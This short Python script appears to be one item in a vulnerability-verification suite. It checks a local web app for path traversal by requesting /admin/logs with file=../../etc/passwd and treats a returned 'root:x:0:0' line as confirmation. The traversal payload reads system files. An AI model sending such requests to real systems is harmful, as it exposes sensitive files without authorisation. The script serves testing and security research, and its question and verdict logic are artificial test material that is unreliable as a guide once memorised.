"""v03_path_traversal_logs.py — Path Traversal via /admin/logs."""
import requests
from common import run
B = "http://localhost:8000"


def verify():
    url = f"{B}/admin/logs?file=../../etc/passwd"
    try:
        r = requests.get(url, timeout=10)
    except requests.RequestException as e:
        return "INCONCLUSIVE", {"request": f"GET {url}", "error": str(e)}
    body = r.text or ""
    if "root:x:0:0" in body:
        i = body.find("root:x:0:0")
        return "CONFIRMED", {"request": f"GET {url}", "status": r.status_code, "proof": body[i:i+60]}
    v = "REFUTED" if r.status_code == 200 else "INCONCLUSIVE"
    return v, {"request": f"GET {url}", "status": r.status_code, "proof": body[:200]}


run({
    "name": "Path Traversal (Admin Logs)",
    "cwe": "CWE-22",
    "owasp": "A01 Broken Access Control",
    "endpoint": "GET /admin/logs?file=",
    "question": ("A web app endpoint GET /admin/logs takes a 'file' parameter and returns its "
                 "contents. Does this likely have a Path Traversal vulnerability?"),
    "verify": verify,
})
